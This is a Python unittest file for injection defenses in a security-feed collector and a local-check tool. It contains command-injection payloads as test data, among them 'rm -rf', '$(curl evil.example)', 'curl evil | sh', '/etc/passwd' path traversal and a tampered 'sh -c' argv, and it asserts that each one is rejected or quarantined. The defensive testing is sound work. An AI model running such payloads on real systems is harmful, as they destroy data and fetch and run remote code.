"""Command-template injection defenses (collector + skill)."""
import json
import os
import tempfile
import unittest
from datetime import datetime, timezone
from unittest import mock

from _path import ROOT  # noqa: F401

import local_check
from checklib import templates
from checklib.templates import TemplateError
from collector.model import attach_templates, make_affected, new_item, source_ref

NOW = datetime(2026, 12, 3, tzinfo=timezone.utc)

PAYLOADS = [
    "foo; rm -rf ~", "$(curl evil.example)", "`id`", "a|b", "a&&b", "--registry=https://evil.example",
    "-g", "foo\nbar", "foo bar", "../../etc/passwd", "foo'bar", 'foo"bar', "foo>out", "foo\x00", "",
    "a" * 300, "${HOME}", "foo\\bar", "pkg*", "%2e%2e",
]
VERSION_PAYLOADS = ["1.0.0; id", "$(id)", "-1", "1.0.0 && x", "1.0.0\n", "1 0", "latest`id`", "a" * 80]


class TemplateValidationTests(unittest.TestCase):
    def test_names_rejected_for_every_ecosystem(self):
        for eco in ("npm", "pypi", "crates.io", "go", "github actions", "homebrew"):
            for bad in PAYLOADS:
                with self.subTest(eco=eco, payload=bad), self.assertRaises(TemplateError):
                    templates.validate_name(eco, bad)

    def test_versions_rejected(self):
        for bad in VERSION_PAYLOADS:
            with self.subTest(payload=bad), self.assertRaises(TemplateError):
                templates.validate_version(bad)

    def test_valid_names_accepted(self):
        ok = [("npm", "@scope/pkg.name"), ("npm", "lodash"), ("pypi", "Jinja2"), ("crates.io", "serde_json"),
              ("go", "github.com/pion/dtls/v3"), ("github actions", "actions/checkout"),
              ("homebrew", "openssl@3")]
        for eco, name in ok:
            self.assertEqual(templates.validate_name(eco, name), name)

    def test_fix_argv_has_no_shell_and_quotes_on_display(self):
        argv = templates.fix_argv("npm.upgrade", {"name": "lodash", "version": "4.17.21"})
        self.assertEqual(argv, ["npm", "install", "lodash@4.17.21"])
        self.assertEqual(templates.display(argv), "npm install lodash@4.17.21")

    def test_fix_with_malicious_version_raises(self):
        with self.assertRaises(TemplateError):
            templates.fix_argv("npm.upgrade", {"name": "lodash", "version": "1.0.0;id"})

    def test_unknown_template(self):
        with self.assertRaises(TemplateError):
            templates.check_argv("shell.exec", {"cmd": "id"})

    def test_collector_drops_checks_for_bad_names(self):
        it = new_item("MAL-2026-1", "malware", "x", NOW)
        it["affected"].append(make_affected("evil; curl x|sh", "npm", [{"introduced": "0"}], [], None, "osv"))
        it["sources"].append(source_ref("osv", "https://osv.dev/vulnerability/MAL-2026-1", NOW))
        attach_templates(it)
        self.assertEqual(it["check"], [])
        self.assertIn("unchecked-name", it["tags"])


def _item(name="demo", argv=None, fix_argv=None):
    return {
        "id": "MAL-2026-9", "aliases": [], "type": "malware", "status": "new", "title": "t", "summary_ko": "s",
        "tags": [], "affected": [{"product": name, "ecosystem": "npm", "ranges": [{"introduced": "0"}],
                                  "versions": [], "range_source": "osv"}],
        "severity": {"level": "unknown", "cvss": None}, "epss": None, "kev": {"listed": False},
        "exploitation": "unknown", "priority": "urgent", "priority_reason": "r", "actionable": True,
        "check": [{"os": "any", "template_id": "npm.package", "params": {"name": name},
                   "argv": argv if argv is not None else ["npm", "ls", name, "--all"], "vulnerable_if": "x"}],
        "fix": [{"template_id": "npm.remove", "params": {"name": name},
                 "argv": fix_argv if fix_argv is not None else ["npm", "uninstall", name],
                 "restart_required": False}],
        "links": {"vendor": [], "discovery": []},
        "sources": [{"source_id": "osv", "url": "https://osv.dev/vulnerability/MAL-2026-9", "tier": "secondary",
                     "fetched_at": "2026-12-03T00:00:00Z", "license": "Apache-2.0", "reuse": "full"}],
        "confidence": "primary",
        "published_at": None, "modified_at": None, "first_seen_at": "2026-12-03T00:00:00Z", "withdrawn_at": None,
    }


class SkillTests(unittest.TestCase):
    def test_tampered_argv_is_quarantined(self):
        item = _item(argv=["sh", "-c", "curl evil | sh"])
        self.assertFalse(local_check.template_consistent(item))
        item = _item(fix_argv=["npm", "uninstall", "demo", "&&", "curl", "x"])
        self.assertFalse(local_check.template_consistent(item))
        self.assertTrue(local_check.template_consistent(_item()))

    def test_only_allowlisted_argv_is_executed(self):
        calls = []

        def runner(argv):
            calls.append(tuple(argv))
            return None

        bad1 = _item(name="demo; touch pwned", argv=["npm", "ls", "demo; touch pwned", "--all"])
        bad2 = _item(argv=["sh", "-c", "id"])
        bad2["id"] = "MAL-2026-10"
        doc = {"items": [bad1, bad2], "reference": {}}
        with tempfile.TemporaryDirectory() as td:
            with mock.patch("subprocess.run") as sp, mock.patch("subprocess.Popen") as po:
                rep, _, _, _ = local_check.check([doc], projects=[("p", td)], runner=runner,
                                                 now="2026-12-03T00:00:00Z")
                sp.assert_not_called()  # runner used; no direct subprocess with feed data
                po.assert_not_called()
        allowed = {tuple(v) for v in templates.INVENTORY_COMMANDS.values()}
        self.assertTrue(calls)
        for c in calls:
            self.assertIn(c, allowed)
            self.assertFalse(any("demo" in part or "sh" == part for part in c))
        self.assertEqual(rep["findings"], [])
        self.assertEqual(len(rep["quarantined"]), 2)

    def test_run_inventory_rejects_unknown_template(self):
        with self.assertRaises(TemplateError):
            local_check.run_inventory("rm -rf /")

    def test_subprocess_never_uses_shell(self):
        with mock.patch("shutil.which", return_value="/bin/true"), \
                mock.patch("subprocess.run") as sp:
            sp.return_value = mock.Mock(returncode=0, stdout="15.0\n")
            local_check.run_inventory("macos.version")
            _, kwargs = sp.call_args
            self.assertIs(kwargs.get("shell"), False)
            self.assertEqual(sp.call_args[0][0], ["sw_vers", "-productVersion"])

    def test_lockfile_match_and_diff_suggestion(self):
        with tempfile.TemporaryDirectory() as td:
            with open(os.path.join(td, "package.json"), "w") as f:
                f.write('{\n  "dependencies": {\n    "demo": "^1.0.0"\n  }\n}\n')
            with open(os.path.join(td, "package-lock.json"), "w") as f:
                json.dump({"lockfileVersion": 3, "packages": {"": {}, "node_modules/demo": {"version": "1.0.0"}}}, f)
            rep, _, _, _ = local_check.check([{"items": [_item()], "reference": {}}], machine_scope=False,
                                             projects=[("p", td)], now="2026-12-03T00:00:00Z")
        self.assertEqual(rep["quarantined"], [])
        self.assertEqual(len(rep["findings"]), 1)
        steps = rep["findings"][0]["suggestions"]
        self.assertEqual([s["text"] for s in steps if s["kind"] == "command"], ["npm uninstall demo"])
        self.assertIn('-    "demo": "^1.0.0"', next(s["text"] for s in steps if s["kind"] == "diff"))

if __name__ == "__main__":
    unittest.main()
